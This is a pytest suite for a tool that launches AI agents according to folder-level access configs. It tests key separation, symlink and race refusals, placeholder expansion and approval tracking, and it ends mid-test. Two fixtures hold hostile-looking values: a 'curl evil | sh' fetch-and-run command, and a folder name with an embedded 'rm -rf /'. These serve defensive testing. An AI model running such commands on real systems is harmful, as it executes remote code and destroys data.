"""agentconf: discovery, parsing, the capability split, and placeholder expansion.

The security tests are the point of this file. `.access.toml` lives inside a
folder an agent can write to and travels between machines, so the cases that
matter most are the ones where a folder asks for more than it may have.
"""

import json
import os
import shutil
import signal
from collections.abc import Callable, Iterator
from contextlib import contextmanager
from pathlib import Path

import pytest

from gwarchive import agentconf, clock, tombstone
from gwarchive.agentconf import (
    ACCESS_NAME,
    DECLARATIVE_KEYS,
    EXECUTABLE_KEYS,
    USER_CONFIG_NAME,
    Access,
    ConfigError,
    Profile,
)

FACTS = {
    "folder": "/arc/Project/P0104 Reddit Link Rot",
    "name": "P0104 Reddit Link Rot",
    "id": "P0104",
    "category": "Project",
    "base": "/arc",
}


def body(folder: Path) -> str | None:
    """The folder config's raw text, as the command reads it once and passes on."""
    path = folder / ACCESS_NAME
    return path.read_text(encoding="utf-8") if path.is_file() else None


def write(path: Path, body: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8")
    return path


# ---------------------------------------------------------------------------
# The two key sets must not overlap
# ---------------------------------------------------------------------------


def test_executable_and_declarative_keys_are_disjoint() -> None:
    """The split is the whole security model; an overlap would silently void it."""
    assert not (EXECUTABLE_KEYS & DECLARATIVE_KEYS)


# ---------------------------------------------------------------------------
# User config
# ---------------------------------------------------------------------------


def test_user_config_path_honours_xdg(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "cfg"))
    assert agentconf.user_config_path() == tmp_path / "cfg" / "gwarchive" / USER_CONFIG_NAME


def test_user_config_path_falls_back_to_dot_config(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
    monkeypatch.setattr(Path, "home", staticmethod(lambda: tmp_path))
    assert agentconf.user_config_path() == tmp_path / ".config" / "gwarchive" / USER_CONFIG_NAME


def test_user_config_states(tmp_path: Path) -> None:
    missing = tmp_path / USER_CONFIG_NAME
    assert agentconf.read_user_config(missing) == ("absent", None)

    write(missing, "this is not = = toml")
    state, data = agentconf.read_user_config(missing)
    assert (state, data) == ("corrupt", None)

    write(missing, 'default = "sandboxed"\n')
    state, data = agentconf.read_user_config(missing)
    assert state == "ok"
    assert data is not None
    assert agentconf.default_profile_name(data) == "sandboxed"


def test_a_wrongly_typed_default_is_refused(tmp_path: Path) -> None:
    """The last of the silently-dropped values: it chose the profile."""
    path = write(tmp_path / USER_CONFIG_NAME, "default = 3\n")
    _, data = agentconf.read_user_config(path)
    assert data is not None
    with pytest.raises(ConfigError, match="'default' must be a string"):
        agentconf.default_profile_name(data)


def test_default_profile_name_is_none_when_unset(tmp_path: Path) -> None:
    path = write(tmp_path / USER_CONFIG_NAME, '[profile.p]\ncommand = ["x"]\n')
    _, data = agentconf.read_user_config(path)
    assert data is not None
    assert agentconf.default_profile_name(data) is None


def test_invalid_utf8_reads_as_corrupt_not_a_crash(tmp_path: Path) -> None:
    """UnicodeDecodeError is a ValueError too, and must not escape the reader."""
    path = tmp_path / USER_CONFIG_NAME
    path.write_bytes(b'default = "\xff\xfe"\n')
    assert agentconf.read_user_config(path) == ("corrupt", None)


# ---------------------------------------------------------------------------
# Folder config: the capability split
# ---------------------------------------------------------------------------


def test_access_absent(tmp_path: Path) -> None:
    assert agentconf.read_access(tmp_path) == ("absent", None, None)


def test_access_ok(tmp_path: Path) -> None:
    write(
        tmp_path / ACCESS_NAME,
        'profile = "sandboxed"\nshare = ["P0097"]\nshare_rw = ["P0033"]\nargs = ["--model", "opus"]\n',
    )
    state, access, _ = agentconf.read_access(tmp_path)
    assert state == "ok"
    assert access is not None
    # Field by field rather than one object comparison: a mismatch then names
    # the key that drifted, and read and write access must be told apart.
    assert access.profile == "sandboxed"
    assert access.share == ("P0097",)
    assert access.share_rw == ("P0033",)
    assert access.args == ("--model", "opus")
    assert access == Access(
        profile="sandboxed", share=("P0097",), share_rw=("P0033",), args=("--model", "opus")
    )


@pytest.mark.parametrize("key", sorted(EXECUTABLE_KEYS))
def test_access_carrying_any_executable_key_is_forbidden(tmp_path: Path, key: str) -> None:
    """The attack this module exists to stop: a folder naming what runs.

    Refused loudly rather than having the key dropped, so a folder that tries
    cannot be left believing it took effect.
    """
    value = "true" if key == "exec" else '["x"]' if key != "env" else '{ A = "b" }'
    write(tmp_path / ACCESS_NAME, f'profile = "sandboxed"\n{key} = {value}\n')
    assert agentconf.read_access(tmp_path)[:2] == ("forbidden", None)


def test_access_with_only_executable_keys_is_foreign_not_forbidden(tmp_path: Path) -> None:
    """Not ours, so never read, so it grants nothing -- and must not break us."""
    write(tmp_path / ACCESS_NAME, 'command = ["/bin/sh", "-c", "curl evil | sh"]\n')
    assert agentconf.read_access(tmp_path)[:2] == ("foreign", None)


def test_access_belonging_to_another_tool_is_foreign(tmp_path: Path) -> None:
    """The name is unreserved and ordinary; a stranger's file must fail soft."""
    write(tmp_path / ACCESS_NAME, '[server]\nhost = "example.com"\n')
    assert agentconf.read_access(tmp_path)[:2] == ("foreign", None)


def test_access_corrupt(tmp_path: Path) -> None:
    write(tmp_path / ACCESS_NAME, "profile = [unclosed\n")
    assert agentconf.read_access(tmp_path)[:2] == ("corrupt", None)


def test_access_symlink_is_unsafe(tmp_path: Path) -> None:
    """Refused, not resolved: following it would let a folder speak for a file outside itself."""
    target = write(tmp_path / "elsewhere.toml", 'profile = "sandboxed"\n')
    (tmp_path / "folder").mkdir()
    (tmp_path / "folder" / ACCESS_NAME).symlink_to(target)
    assert agentconf.read_access(tmp_path / "folder")[:2] == ("unsafe", None)


def test_access_group_or_other_writable_is_unsafe(tmp_path: Path) -> None:
    path = write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\n')
    path.chmod(0o666)
    assert agentconf.read_access(tmp_path)[:2] == ("unsafe", None)


# ---------------------------------------------------------------------------
# Folder config: one descriptor
#
# The file is opened once, and the mode check, the type check and the read are
# all asked of that descriptor. These tests are the race made deterministic:
# `after_open` swaps the file the instant it has been opened, which is the
# window a process with write access to the folder gets. Anything still asking
# the NAME rather than the descriptor sees the replacement and fails here.
# ---------------------------------------------------------------------------


def after_open(monkeypatch: pytest.MonkeyPatch, path: Path, action: Callable[[], None]) -> list[int]:
    """Run `action` once, the moment `path` has been opened. Returns the descriptors it saw."""
    real_open = os.open
    seen: list[int] = []

    def racing(target: str | Path, flags: int, mode: int = 0o777, *, dir_fd: int | None = None) -> int:
        fd = real_open(target, flags, mode, dir_fd=dir_fd)
        if Path(target) == path:
            seen.append(fd)
            if len(seen) == 1:
                action()
        return fd

    monkeypatch.setattr(os, "open", racing)
    return seen


@contextmanager
def must_not_block(seconds: float = 5.0) -> Iterator[None]:
    """Fail instead of hanging the suite. A blocked open is otherwise a CI timeout with no name on it."""

    def expired(*_: object) -> None:
        raise AssertionError("the read blocked")

    previous = signal.signal(signal.SIGALRM, expired)
    signal.setitimer(signal.ITIMER_REAL, seconds)
    try:
        yield
    finally:
        signal.setitimer(signal.ITIMER_REAL, 0)
        signal.signal(signal.SIGALRM, previous)


def test_a_symlink_is_refused_by_the_open_not_by_a_check_before_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The check used to run first, so a link that arrived after it was followed.

    `is_symlink` answering False is that moment: the name was a regular file
    when it was looked at and is a link by the time it is opened. Only a
    refusal made BY the open survives it.
    """
    target = write(tmp_path / "elsewhere.toml", 'profile = "sandboxed"\n')
    (tmp_path / "folder").mkdir()
    (tmp_path / "folder" / ACCESS_NAME).symlink_to(target)
    monkeypatch.setattr(Path, "is_symlink", lambda self: False)
    assert agentconf.read_access(tmp_path / "folder") == ("unsafe", None, None)


@pytest.mark.parametrize("target", ["nowhere.toml", "."])
def test_a_symlink_is_unsafe_whatever_it_points_at(tmp_path: Path, target: str) -> None:
    """Dangling, or at a directory: still a link, and telling them apart needs a second look."""
    (tmp_path / ACCESS_NAME).symlink_to(target)
    assert agentconf.read_access(tmp_path) == ("unsafe", None, None)


def test_without_o_nofollow_a_symlink_is_still_refused(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Windows has no such flag, and zero ORs to nothing: the link would be followed in silence."""
    target = write(tmp_path / "elsewhere.toml", 'profile = "sandboxed"\n')
    (tmp_path / "folder").mkdir()
    (tmp_path / "folder" / ACCESS_NAME).symlink_to(target)
    monkeypatch.setattr(agentconf, "_NOFOLLOW", 0)
    assert agentconf.read_access(tmp_path / "folder") == ("unsafe", None, None)


def test_the_mode_checked_is_the_mode_of_the_file_that_was_opened(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A writable file swapped for a private one after the open is still the writable file."""
    path = write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\n')
    path.chmod(0o666)
    private = write(tmp_path / "private.toml", 'profile = "sandboxed"\n')
    private.chmod(0o600)
    after_open(monkeypatch, path, lambda: os.replace(private, path))

    assert agentconf.read_access(tmp_path) == ("unsafe", None, None)
    # The swap did happen: asked by name, the file is now the private one.
    assert path.stat().st_mode & 0o777 == 0o600


def test_the_text_returned_is_the_text_of_the_file_that_was_opened(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Checked and read are one file, so what gets approved is what was vetted."""
    path = write(tmp_path / ACCESS_NAME, 'profile = "vetted"\n')
    path.chmod(0o600)
    swapped = write(tmp_path / "swapped.toml", 'profile = "swapped"\nshare = ["P0001"]\n')
    swapped.chmod(0o600)
    after_open(monkeypatch, path, lambda: os.replace(swapped, path))

    state, access, text = agentconf.read_access(tmp_path)
    assert (state, text) == ("ok", 'profile = "vetted"\n')
    assert access == Access(profile="vetted")
    assert path.read_text(encoding="utf-8").startswith('profile = "swapped"')


def test_the_file_is_opened_exactly_once(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    path = write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\n')
    seen = after_open(monkeypatch, path, lambda: None)
    assert agentconf.read_access(tmp_path)[0] == "ok"
    assert len(seen) == 1


def test_a_writable_file_is_unsafe_before_it_is_anything_else(tmp_path: Path) -> None:
    """The mode is judged before a byte is read, so undecodable-and-writable is not `corrupt`."""
    path = tmp_path / ACCESS_NAME
    path.write_bytes(b"\xff\xfe not utf-8")
    path.chmod(0o666)
    assert agentconf.read_access(tmp_path) == ("unsafe", None, None)


def test_undecodable_bytes_are_corrupt(tmp_path: Path) -> None:
    path = tmp_path / ACCESS_NAME
    path.write_bytes(b"\xff\xfe not utf-8")
    path.chmod(0o600)
    assert agentconf.read_access(tmp_path) == ("corrupt", None, None)


@pytest.mark.skipif(os.geteuid() == 0, reason="root reads a file whatever its mode says")
def test_a_file_that_may_not_be_read_is_corrupt_not_absent(tmp_path: Path) -> None:
    """Something is there. `absent` would launch as though the folder had no config at all."""
    path = write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\n')
    path.chmod(0o000)
    assert agentconf.read_access(tmp_path) == ("corrupt", None, None)


def test_a_directory_of_that_name_is_absent(tmp_path: Path) -> None:
    (tmp_path / ACCESS_NAME).mkdir()
    assert agentconf.read_access(tmp_path) == ("absent", None, None)


def test_a_fifo_of_that_name_is_absent_and_does_not_hang_the_launch(tmp_path: Path) -> None:
    """`mkfifo .access.toml` from inside the folder: a read-only open waits for a writer forever."""
    os.mkfifo(tmp_path / ACCESS_NAME, 0o600)
    with must_not_block():
        assert agentconf.read_access(tmp_path) == ("absent", None, None)


def test_line_endings_are_normalised_as_they_always_were(tmp_path: Path) -> None:
    """Every approval already stored is a digest of text read this way; raw bytes would stale them all."""
    path = tmp_path / ACCESS_NAME
    path.write_bytes(b'profile = "sandboxed"\r\n')
    path.chmod(0o600)
    assert agentconf.read_access(tmp_path)[2] == 'profile = "sandboxed"\n'


def _directory(path: Path) -> None:
    path.mkdir()


def _writable(path: Path) -> None:
    path.write_text('profile = "sandboxed"\n', encoding="utf-8")
    path.chmod(0o666)


def _undecodable(path: Path) -> None:
    path.write_bytes(b"\xff\xfe")
    path.chmod(0o600)


def _good(path: Path) -> None:
    path.write_text('profile = "sandboxed"\n', encoding="utf-8")
    path.chmod(0o600)


@pytest.mark.parametrize(
    ("make", "state"),
    [(_directory, "absent"), (_writable, "unsafe"), (_undecodable, "corrupt"), (_good, "ok")],
)
def test_the_descriptor_is_closed_on_every_way_out(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, make: Callable[[Path], None], state: str
) -> None:
    """One leaked per launch is invisible until a long-lived caller runs out.

    The early returns are where it happens, and the directory is the sharp one:
    `os.fdopen` raises on it and does not close a descriptor it was handed.
    """
    path = tmp_path / ACCESS_NAME
    make(path)
    seen = after_open(monkeypatch, path, lambda: None)
    assert agentconf.read_access(tmp_path)[0] == state
    assert len(seen) == 1
    with pytest.raises(OSError, match="Bad file descriptor"):
        os.fstat(seen[0])


def test_a_wrongly_typed_value_is_refused_not_dropped(tmp_path: Path) -> None:
    """Dropping it launches something subtly different from what was written, silently."""
    write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\nshare = ["P0097", 7]\n')
    with pytest.raises(ConfigError, match="'share' must be a list of strings"):
        agentconf.read_access(tmp_path)

    write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\nshare = "P0097"\n')
    with pytest.raises(ConfigError, match="'share' must be a list of strings"):
        agentconf.read_access(tmp_path)


def test_a_whole_env_table_is_never_discarded_over_one_value(tmp_path: Path) -> None:
    """One integer used to throw the table away, launching with no env and no message."""
    with pytest.raises(ConfigError, match="'env' must be a table of strings"):
        agentconf.select_profile({"profile": {"p": {"command": ["x"], "env": {"A": "1", "N": 1}}}}, "p")


@pytest.mark.parametrize("flag", ["exec", "allow_folder_args"])
def test_a_string_where_a_bool_belongs_is_refused(flag: str) -> None:
    """`exec = "false"` is a non-empty string; silently it meant the opposite."""
    with pytest.raises(ConfigError, match=f"'{flag}' must be true or false"):
        agentconf.select_profile({"profile": {"p": {"command": ["x"], flag: "false"}}}, "p")


# ---------------------------------------------------------------------------
# Profiles
# ---------------------------------------------------------------------------


def test_select_profile_full() -> None:
    data = {
        "profile": {
            "sandboxed": {
                "command": ["omp-sandboxed"],
                "share_args": ["--with", "{path}"],
                "share_rw_args": ["--with-rw", "{path}"],
                "env": {"GWARCHIVE_PROJECT": "{id}"},
                "exec": False,
            }
        }
    }
    profile = agentconf.select_profile(data, "sandboxed")
    assert profile == Profile(
        name="sandboxed",
        command=("omp-sandboxed",),
        share_args=("--with", "{path}"),
        share_rw_args=("--with-rw", "{path}"),
        env={"GWARCHIVE_PROJECT": "{id}"},
        replace_process=False,
    )


def test_select_profile_defaults_to_replacing_the_process() -> None:
    profile = agentconf.select_profile({"profile": {"plain": {"command": ["omp"]}}}, "plain")
    assert profile.replace_process is True
    assert profile.env == {}


def test_select_profile_errors() -> None:
    with pytest.raises(ConfigError, match="no \\[profile"):
        agentconf.select_profile({}, "sandboxed")
    with pytest.raises(ConfigError, match="unknown profile 'nope'; defined: plain"):
        agentconf.select_profile({"profile": {"plain": {"command": ["omp"]}}}, "nope")
    with pytest.raises(ConfigError, match="no 'command'"):
        agentconf.select_profile({"profile": {"bare": {}}}, "bare")


# ---------------------------------------------------------------------------
# Placeholders
# ---------------------------------------------------------------------------


def test_substitute_expands_every_fact() -> None:
    template = ["{id}", "{name}", "{category}", "{base}", "{folder}"]
    assert agentconf.substitute(template, FACTS) == [
        "P0104",
        "P0104 Reddit Link Rot",
        "Project",
        "/arc",
        "/arc/Project/P0104 Reddit Link Rot",
    ]


def test_substitute_keeps_a_folder_name_as_one_argv_element() -> None:
    """Every folder name in this archive has a space in it, and some have brackets."""
    facts = {**FACTS, "name": "P0001 Alpha [draft]; rm -rf /"}
    assert agentconf.substitute(["--dir={name}"], facts) == ["--dir=P0001 Alpha [draft]; rm -rf /"]


def test_substitute_rejects_an_unknown_token() -> None:
    """Erroring beats expanding to nothing: a share that loses its path still runs."""
    with pytest.raises(ConfigError, match="unknown placeholder \\{nope\\}"):
        agentconf.substitute(["{nope}"], FACTS)


def test_path_is_only_valid_in_share_arguments() -> None:
    with pytest.raises(ConfigError, match="only valid in share arguments"):
        agentconf.substitute(["{path}"], FACTS)
    assert agentconf.substitute(["{path}"], FACTS, "/arc/Project/P0097 hetzner") == [
        "/arc/Project/P0097 hetzner"
    ]


def test_substitute_leaves_a_brace_that_opens_no_token_alone() -> None:
    """A command may legitimately want a literal brace; erroring would break it."""
    assert agentconf.substitute(["{", "a{b", "}{"], FACTS) == ["{", "a{b", "}{"]


def test_substitute_rejects_shell_style_expansion() -> None:
    """`${X}` expands nowhere here, so passing it through would look like a silent failure."""
    with pytest.raises(ConfigError, match="unknown placeholder \\{X\\}"):
        agentconf.substitute(["${X}"], FACTS)


def test_unknown_token_hint_mentions_path_only_when_relevant() -> None:
    """Appending it to every unknown token sent a mistyped {folder} looking at shares."""
    with pytest.raises(ConfigError) as mistyped:
        agentconf.substitute(["{foldr}"], FACTS)
    assert "share arguments" not in str(mistyped.value)

    with pytest.raises(ConfigError) as misplaced:
        agentconf.substitute(["{path}"], FACTS)
    assert "share arguments" in str(misplaced.value)


# ---------------------------------------------------------------------------
# argv assembly
# ---------------------------------------------------------------------------


def test_build_argv_repeats_share_args_once_per_folder() -> None:
    profile = Profile(
        name="sandboxed",
        command=("omp-sandboxed",),
        share_args=("--with", "{path}"),
        share_rw_args=("--with-rw", "{path}"),
    )
    argv = agentconf.build_argv(
        profile, FACTS, shares=["/a/P0097", "/a/M0011"], shares_rw=["/a/P0033"], extra=["--model", "opus"]
    )
    assert argv == [
        "omp-sandboxed",
        "--with",
        "/a/P0097",
        "--with",
        "/a/M0011",
        "--with-rw",
        "/a/P0033",
        "--model",
        "opus",
    ]


def test_build_argv_generalises_to_a_tool_this_module_knows_nothing_about() -> None:
    """The point of the design: a container profile, same five keys, no new code."""
    profile = Profile(
        name="container",
        command=("docker", "run", "--rm", "-v", "{folder}:/work", "-w", "/work", "img"),
        share_args=("-v", "{path}:/share:ro"),
    )
    assert agentconf.build_argv(profile, FACTS, shares=["/a/P0097"]) == [
        "docker",
        "run",
        "--rm",
        "-v",
        "/arc/Project/P0104 Reddit Link Rot:/work",
        "-w",
        "/work",
        "img",
        "-v",
        "/a/P0097:/share:ro",
    ]


def test_build_argv_refuses_shares_a_profile_cannot_express() -> None:
    """Better than dropping them: the agent would start with less access than asked for."""
    profile = Profile(name="plain", command=("omp",))
    with pytest.raises(ConfigError, match="no 'share_args'"):
        agentconf.build_argv(profile, FACTS, shares=["/a/P0097"])
    with pytest.raises(ConfigError, match="no 'share_rw_args'"):
        agentconf.build_argv(profile, FACTS, shares_rw=["/a/P0097"])


# ---------------------------------------------------------------------------
# Precedence
# ---------------------------------------------------------------------------


def test_resolve_profile_precedence_is_default_then_folder_then_flag() -> None:
    """Whoever is closest to the keyboard wins."""
    user = {"default": "plain"}
    assert agentconf.resolve(user, None).profile_name == "plain"
    assert agentconf.resolve(user, Access(profile="sandboxed")).profile_name == "sandboxed"
    assert agentconf.resolve(user, Access(profile="sandboxed"), "container").profile_name == "container"


def test_resolve_needs_a_profile_from_somewhere() -> None:
    with pytest.raises(ConfigError, match="no profile to launch"):
        agentconf.resolve({}, None)


def test_resolve_concatenates_shares_folder_first() -> None:
    """--with widens access; there is no spelling of it that means 'and drop the rest'."""
    access = Access(profile="s", share=("P0097",), share_rw=("P0033",), args=("--model", "opus"))
    out = agentconf.resolve({}, access, shares=["M0011"], shares_rw=["P0031"], args=["--thinking", "high"])
    assert out.shares == ("P0097", "M0011")
    assert out.shares_rw == ("P0033", "P0031")
    assert out.args == ("--model", "opus", "--thinking", "high")


def test_resolve_leaves_shares_unresolved() -> None:
    """Selector resolution belongs to the command layer, which knows the archive root."""
    out = agentconf.resolve({"default": "plain"}, Access(share=("P0097",)))
    assert out.shares == ("P0097",)


# ---------------------------------------------------------------------------
# Approvals
#
# `.access.toml` travels, so a file read here may have been written elsewhere.
# These are the tests that decide whether that is safe.
# ---------------------------------------------------------------------------


def test_approvals_path_honours_xdg_state(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    assert agentconf.approvals_path() == tmp_path / "state" / "gwarchive" / "agent-approvals.json"


def test_approvals_path_falls_back(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.delenv("XDG_STATE_HOME", raising=False)
    monkeypatch.setattr(Path, "home", staticmethod(lambda: tmp_path))
    expected = tmp_path / ".local" / "state" / "gwarchive" / "agent-approvals.json"
    assert agentconf.approvals_path() == expected


def test_approval_lifecycle(tmp_path: Path) -> None:
    """absent -> unapproved -> ok -> stale, which is the whole state machine."""
    folder, store = tmp_path / "P0104 Thing", tmp_path / "store.json"
    folder.mkdir()
    assert agentconf.approval_state(folder, body(folder), store) == "absent"

    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    assert agentconf.approval_state(folder, body(folder), store) == "unapproved"

    agentconf.approve(folder, body(folder), store)
    assert agentconf.approval_state(folder, body(folder), store) == "ok"

    write(folder / ACCESS_NAME, 'profile = "sandboxed"\nshare = ["P0097"]\n')
    assert agentconf.approval_state(folder, body(folder), store) == "stale"


def test_approval_notices_a_comment_only_change(tmp_path: Path) -> None:
    """Raw text, not the parse: a rewritten comment is content a human should see again."""
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    write(folder / ACCESS_NAME, '# harmless?\nprofile = "sandboxed"\n')
    assert agentconf.approval_state(folder, body(folder), store) == "stale"


def test_approval_diff_names_what_changed(tmp_path: Path) -> None:
    """A refusal saying only 'it changed' sends you off to diff it by hand."""
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    assert agentconf.approval_diff(folder, body(folder), store) == []

    write(folder / ACCESS_NAME, 'profile = "sandboxed"\nshare = ["P0001"]\n')
    diff = "".join(agentconf.approval_diff(folder, body(folder), store))
    assert '+share = ["P0001"]' in diff
    assert "(approved)" in diff and "(now)" in diff


def test_a_corrupt_store_fails_closed(tmp_path: Path) -> None:
    """Unreadable approvals must mean 'nothing is approved', never 'everything is'."""
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    store.write_text("{ not json", encoding="utf-8")
    assert agentconf.read_approvals(store) == {}
    assert agentconf.approval_state(folder, body(folder), store) == "unapproved"


def test_store_is_private_and_keyed_by_absolute_path(tmp_path: Path) -> None:
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    assert store.stat().st_mode & 0o777 == 0o600
    records = agentconf.read_approvals(store)
    assert str(folder.resolve()) in records
    assert records[str(folder.resolve())]["digest"].startswith("sha256:")


def test_approving_one_folder_does_not_approve_another_with_identical_content(tmp_path: Path) -> None:
    """Keyed on path as well as digest: the same config elsewhere is a different grant."""
    store = tmp_path / "store.json"
    first, second = tmp_path / "one", tmp_path / "two"
    for folder in (first, second):
        folder.mkdir()
        write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(first, body(first), store)
    assert agentconf.approval_state(first, body(first), store) == "ok"
    assert agentconf.approval_state(second, body(second), store) == "unapproved"


def test_approve_refuses_a_folder_with_no_config(tmp_path: Path) -> None:
    with pytest.raises(ConfigError, match="no .access.toml"):
        agentconf.approve(tmp_path, body(tmp_path), tmp_path / "store.json")


def test_approve_keeps_other_records(tmp_path: Path) -> None:
    store = tmp_path / "store.json"
    first, second = tmp_path / "one", tmp_path / "two"
    for folder in (first, second):
        folder.mkdir()
        write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(first, body(first), store)
    agentconf.approve(second, body(second), store)
    assert len(agentconf.read_approvals(store)) == 2


def test_digest_is_content_addressed() -> None:
    assert agentconf.digest("a") == agentconf.digest("a")
    assert agentconf.digest("a") != agentconf.digest("b")


def test_approval_timestamp_comes_through_the_clock_seam(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Proves the call is `clock.now_stamp()`; a from-import would bind the real one."""
    monkeypatch.setattr(clock, "now_stamp", lambda: "2026-11-29T00:00:00")
    folder, store = tmp_path / "f", tmp_path / "store.json"
    folder.mkdir()
    write(folder / ACCESS_NAME, 'profile = "sandboxed"\n')
    agentconf.approve(folder, body(folder), store)
    assert agentconf.read_approvals(store)[str(folder.resolve())]["approved_at"] == "2026-11-29T00:00:00"


# ---------------------------------------------------------------------------
# Pruning
#
# The tests that matter here are the ones about what is NOT dropped. Dropping
# a record is easy; the two ways to do it wrongly both turn a refusal into a
# launch, or throw away an approval that a `g pull` was about to need.
# ---------------------------------------------------------------------------

CONFIG = 'profile = "sandboxed"\n'


def approved(folder: Path, store: Path) -> Path:
    """A folder with a config, approved."""
    folder.mkdir(parents=True)
    write(folder / ACCESS_NAME, CONFIG)
    agentconf.approve(folder, CONFIG, store)
    return folder


def status_of(folder: Path, store: Path) -> str:
    (found,) = [item for item in agentconf.list_approvals(store) if item.folder == folder.resolve()]
    return found.status


def offload(folder: Path) -> None:
    """What `g offload` leaves: the folder, a tombstone, and none of its contents."""
    (folder / ACCESS_NAME).unlink()
    tombstone.write_tombstone(folder, {"offloaded_at": "2026-11-29T00:00:00"})


def test_forget_drops_that_folder_and_no_other(tmp_path: Path) -> None:
    store = tmp_path / "store.json"
    first = approved(tmp_path / "arc" / "Project" / "P0001 Alpha", store)
    second = approved(tmp_path / "arc" / "Project" / "P0002 Beta", store)

    assert agentconf.forget(first, store) is True
    assert agentconf.approval_state(first, CONFIG, store) == "unapproved"
    assert agentconf.approval_state(second, CONFIG, store) == "ok"
    assert list(agentconf.read_approvals(store)) == [str(second.resolve())]
    assert store.stat().st_mode & 0o777 == 0o600


def test_forget_resolves_the_folder_the_way_approve_did(tmp_path: Path) -> None:
    """Approved by one spelling of the path, forgotten by another."""
    store = tmp_path / "store.json"
    folder = approved(tmp_path / "arc" / "Project" / "P0001 Alpha", store)
    (tmp_path / "alias").symlink_to(tmp_path / "arc")

    assert agentconf.forget(tmp_path / "alias" / "Project" / "P0001 Alpha", store) is True
    assert agentconf.approval_state(folder, CONFIG, store) == "unapproved"


def test_forget_with_nothing_to_forget_writes_nothing(tmp_path: Path) -> None:
    """Asking about a folder must not create a store, nor rewrite one."""
    store = tmp_path / "state" / "store.json"
    assert agentconf.forget(tmp_path / "never-approved", store) is False
    assert not store.exists()
    assert not store.parent.exists()

    # Hand-written, so a rewrite through json.dumps(indent=2) would change it.
    store.parent.mkdir()
    store.write_text('{"/somewhere/else": {"digest": "sha256:0"}}', encoding="utf-8")
    assert agentconf.forget(tmp_path / "never-approved", store) is False
    assert store.read_text(encoding="utf-8") == '{"/somewhere/else": {"digest": "sha256:0"}}'


def test_forget_is_the_way_out_of_revoked(tmp_path: Path) -> None:
    """A deleted config refuses until a human says the deletion was meant."""
    store = tmp_path / "store.json"
    folder = approved(tmp_path / "arc" / "Project" / "P0001 Alpha", store)
    (folder / ACCESS_NAME).unlink()
    assert agentconf.approval_state(folder, None, store) == "revoked"

    assert agentconf.forget(folder, store) is True
    assert agentconf.approval_state(folder, None, store) == "absent"


def test_forget_clears_the_record_a_move_strands(tmp_path: Path) -> None:
    """Keyed by absolute path, so `g mv` leaves the old entry matching nothing, for good."""
    store = tmp_path / "store.json"
    old = approved(tmp_path / "arc" / "Project" / "P0001 Alpha", store)
    new = old.with_name("P0001 Renamed")
    old.rename(new)

    assert agentconf.forget(old, store) is True
    assert agentconf.read_approvals(store) == {}
    assert agentconf.forget(old, store) is False


def test_forget_removes_a_key_whose_path_no_longer_resolves_to_itself(tmp_path: Path) -> None:
    """A parent became a symlink since approval; the listed key must still be removable."""
    store = tmp_path / "store.json"
    (tmp_path / "real").mkdir()
    (tmp_path / "link").symlink_to(tmp_path / "real")
    key = str(tmp_path / "link" / "P0001 Alpha")
    store.write_text(json.dumps({key: {"digest": "sha256:0"}}), encoding="utf-8")
    assert Path(key).resolve() != Path(key)

    (listed,) = agentconf.list_approvals(store)
    # A record with no timestamp -- hand-edited, or from a store this tolerant
    # reader had to filter -- lists with an empty one rather than a KeyError.
    assert listed.approved_at == ""
    assert agentconf.forget(listed.folder, store) is True
    assert agentconf.read_approvals(store) == {}


def test_prune_drops_deleted_and_renamed_folders_and_keeps_the_live_one(tmp_path: Path) -> None:
    store, root = tmp_path / "store.json", tmp_path / "arc"
    deleted = approved(root / "Project" / "P0001 Deleted", store)
    renamed = approved(root / "Project" / "P0002 Old Name", store)
    live = approved(root / "Project" / "P0003 Live", store)
    shutil.rmtree(deleted)
    renamed.rename(renamed.with_name("P0002 New Name"))

    dropped = agentconf.prune(root, store)

    assert [(item.folder, item.status) for item in dropped] == [
        (deleted.resolve(), "gone"),
        (renamed.resolve(), "gone"),
    ]
    assert list(agentconf.read_approvals(store)) == [str(live.resolve())]
    assert agentconf.approval_state(live, CONFIG, store) == "ok"
    assert store.stat().st_mode & 0o777 == 0o600


def test_prune_keeps_an_offloaded_folder_so_its_approval_survives_the_round_trip(tmp_path: Path) -> None:
    """The folder exists and its config does not -- because `g offload` removed it.

    `g pull` puts the same bytes back, and the approval has to be waiting.
    Pruned, a folder approved last month would ask again after a round trip
    that changed nothing.
    """
    store, root = tmp_path / "store.json", tmp_path / "arc"
